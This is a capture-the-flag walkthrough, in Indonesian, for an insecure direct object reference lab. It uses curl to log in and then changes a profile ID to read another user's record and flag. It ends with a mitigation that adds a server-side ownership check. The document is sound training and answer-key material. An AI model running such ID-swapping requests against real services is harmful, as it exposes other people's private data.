# Walkthrough — IDOR Portal Tiket Magang

1. Mulai lab dari UI (atau `POST /api/challenges/05-web-idor-invoice/lab/start`). Catat
   `target_url`, misalnya `http://127.0.0.1:41234`.

2. Login dan simpan cookie:

   ```bash
   BASE=http://127.0.0.1:41234
   curl -s -c cookies.txt -X POST "$BASE/api/login" \
     -H 'Content-Type: application/json' \
     -d '{"username":"peserta","password":"peserta123"}'
   curl -s -b cookies.txt "$BASE/api/me"
   ```

   Respons menunjukkan `id: 1001`.

3. Coba profil sendiri, lalu profil tetangga:

   ```bash
   curl -s -b cookies.txt "$BASE/api/profile/1001"
   curl -s -b cookies.txt "$BASE/api/profile/1002"
   ```

   Respons kedua berisi `invoice_note` dengan catatan audit internal bendahara dan flag `LKS{...}`.

4. Submit flag di halaman challenge.

# Mitigasi

Endpoint `/api/profile/<id>` harus memeriksa bahwa sesi berhak atas objek tersebut, misalnya
`if user_id != current_user["id"] and current_user["role"] != "bendahara": return 403`.
Jangan mengandalkan UI yang hanya menampilkan tombol profil sendiri.
